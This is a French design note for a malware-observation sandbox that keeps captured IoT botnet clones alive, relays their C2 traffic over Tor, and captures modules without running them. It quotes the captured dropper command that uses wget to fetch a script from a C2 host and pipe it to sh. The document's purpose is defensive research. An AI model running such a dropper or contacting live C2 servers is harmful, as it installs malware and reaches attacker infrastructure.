<!--
  SPDX-License-Identifier: LicenseRef-CMSD-1.0
  Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
  Source-Disclosed License — All rights reserved except as expressly granted.
  See LICENCE-CMSD-1.0.md for terms.
-->

# SBX Vivarium : C2 vivant, permanence, DHT privée (#4663)

Suite de #4661 (C2 Catcher adaptateurs). Trois volets. **Tous OFF par défaut**, armés par geste explicite, un passage
à la fois, audités. Base déjà en place : relais Tor du puits (`internal/puits/relais_tor.go` : `prendreRelaisTor`,
`composerTor`, une connexion par passage, SOCKS 127.0.0.1 seulement), réglage `[c2.relais_tor]`, file de notifications
`secubox-garde`.

## Invariants (non négociables, vérifiés en relecture)

1. Aucune sortie vers une cible réelle sauf le canal de contrôle vers le C2 **armé**, et **seulement par Tor**. Jamais
   notre IP. Tor absent → refus, jamais en clair (déjà garanti par relais_tor.go).
2. Les attaques du robot (exploits, scans, C2 secondaires, DHT publique) restent **coupées au puits**. Diode.
3. Rien de ce que le C2 envoie n'est **exécuté** ni **relayé vers un tiers**. Les modules sont rangés pour analyse.
4. Liste blanche de C2 **par session** ; un nouveau C2/pair annoncé par le robot n'est jamais relayé sans ré-armement.
5. Échec fermé ; OFF par défaut (réglage absent = inerte, mode #4661).

## V-vivant — canal de contrôle + modules

- Geste `c2-vivant-armer ID DEST[,DEST…]` (ctl root, sudoers étroit) : arme pour CE passage la liste de C2 autorisés
  au relais Tor. `c2-vivant-desarmer ID`. Réutilise `prendreRelaisTor` étendu d'« une connexion » à « les connexions
  vers un DEST de la liste » (toujours bornées : nombre, octets/sens, durée).
- Modules poussés par le C2 (réponse de téléchargement sur le canal) : captés, rangés `c2/modules/<sha>`, bornés,
  **jamais** déposés dans le clone ni exécutés. Journal `verdict:"emule"`/`"relais_tor"` selon le cas.
- Un DEST hors liste reste au puits (`hors_session`/inerte). Changement de C2 observé → proposition de ré-armement.

## Signalement (dormant → activation)

- Tant que le C2 n'envoie rien : silence.
- À une activation — tâche reçue (iothunt `#TASK`, Mozi ordre), push de module, nouveau C2/pair annoncé — le puits écrit
  une alerte `alertes.jsonl` du passage ET enfile une notification `secubox-garde` (courriel/SMS) + une entrée Hall +
  `audit.log`. Débit borné (une alerte par type et par fenêtre, pas d'inondation). Le contenu de l'ordre est enregistré,
  jamais exécuté.

## Permanence (vivarium : proposer → armer)

- Détection : le puits voit un **C2 vivant** (échange établi, pas un SYN mort) dans une session → émet une PROPOSITION
  (`propositions.jsonl` + Hall), jamais automatique.
- `permanence-armer ID` (geste) → pensionnaire : le clone est maintenu vivant au-delà de `DUREE_MAX` (240 s), borné
  CPU/mémoire/disque (cgroup du LXC), **un seul pensionnaire à la fois** (quota à élargir plus tard). `permanence-retirer ID`.
- Arrêt automatique si une borne est franchie ; audité. Disque : passages déjà sur SSD (gk6).

> **État de livraison (0.21.0, #4663).** Livrés et testés : V1b (catalogue + aiguillage HTTP acceptant), V-vivant
> (relais C2 par Tor + capture modules), V4 (réponse DHT privée bornée), Signalement (alertes.jsonl + demande garde +
> audit, débit borné), gestes d'armement `c2.json` (vivant/v4) ; **permanence (0.21.0)** : `proposer()` (C2 vivant =
> paquets > syn ET octets > 0 → `propositions.jsonl` bornée, une par empreinte), pensionnaire UNIQUE
> (`<run>/pensionnaire.json`, quota, double tampon, audit), gestes ctl `permanence-armer|retirer`, et la glu
> `passage.py` : émission de la proposition en fin de rapport + relais `<run>/alertes-garde/` → audit (`sas_banc_alerte`),
> puis consommation. **Reste à faire** (documenté, sans driver réel ni testable en CI unitaire) : la SURVIE effective du
> clone en pensionnaire (keepalive au-delà de `DUREE_MAX`, bornes cgroup du LXC — à valider sur gk6 avec un vrai C2
> vivant à retenir) ; le geste `c2-iothunt-servir` (dépôt catalogue, attend une capture iothunt réelle) ; la
> notification garde (courriel/SMS) et l'entrée Hall à partir des demandes relayées.

## V4 — DHT privée (Mozi)

- Étend le décodeur `c2_dht.go` (observation, #4661) d'une **réponse** bornée aux `find_node`/`get_peers` : ne désigne
  QUE des adresses du pont (`10.101.0.0/24` : autres clones, puits), jamais un pair public. `announce_peer` enregistré,
  jamais propagé. Réponses seulement si V4 armé pour le passage ; sinon observation seule.

## Hors périmètre / plus tard

V6 signatures défensives ; quota > 1 pensionnaire ; port UDP d'origine ; vue Hall dédiée vivarium (au-delà du panneau
existant). iothunt HTTP en vrai : attend une vraie capture de dropper iothunt (pas de session fabriquée).

## V1b — servir iothunt inertement (pour qu'il VIVE)

Constat (11/12, rejeu des sessions iothunt `20261210T091150Z…`, `20261208T232836Z…`) : la commande déposée est
`wget http://<C2>:8081/agent/install?token=… ; sh`. Le port 8081 tombe sur l'acceptant TCP (ne sert rien) et #4657
refuse la requête (`?token=`). L'agent ne s'installe donc jamais dans le clone → V1 (checkin/poll → OK 60) jamais exercé.

Pour garder iothunt vivant dans le vivarium, DEUX chemins (précision du propriétaire, 11/12), tous deux implémentés :

- **path 1 — servir du CATALOGUE (défaut, inerte).** `/agent/install` et `/agent/agent.sh` sont servis au clone depuis
  le CATALOGUE du passage (artefacts DÉJÀ capturés, jamais un binaire neuf). C'est la remise de catalogue déjà en place
  (#4574/#4657, verdict `catalogue`), qui sert MÊME avec une query string (`?token=…`) : seul le nom final compte.
  L'agent s'installe → ses `checkin`/`poll` tombent sur l'adaptateur iothunt → `OK 60`/vide → robot observé. Aucune
  sortie réelle. Catalogue vide ⇒ 404 (#4661/#4574 inchangé). Le geste `c2-iothunt-servir ID` ne fait que DÉPOSER les
  artefacts capturés dans `passages/<id>/catalogue/` ; rien à armer côté puits. (Côté aiguillage : l'acceptant TCP route
  déjà un flux HTTP `GET` — dont `/agent/*` sur un port haut comme 8081 — vers le gestionnaire via `trier`+`remettreHTTP`.)

- **path 2 — RELAIS par Tor (armé, mode vivant).** Quand la destination d'origine figure dans la liste blanche vivant
  (`c2-vivant-armer`), la requête `/agent/install?token=…` est RELAYÉE vers le vrai C2 PAR TOR seulement (`composerTor`),
  query string CONSERVÉE (protocole du C2) ; on récupère l'install réel et ses évolutions, captés dans `c2/modules/<sha>`,
  jamais exécutés ni déposés dans le clone. Tor absent/refus ⇒ connexion coupée, JAMAIS en clair, JAMAIS notre IP.

Le refus des query strings du relais NOMMÉ de session (#4657, anti-exfiltration EN CLAIR) reste intact : path 2 est un
chemin distinct, Tor-only, borné, limité aux seuls C2 explicitement armés. Invariant : sans armement, aucune sortie
réelle ; ne JAMAIS servir un artefact hors catalogue ; le relais réel est Tor-only et borné.
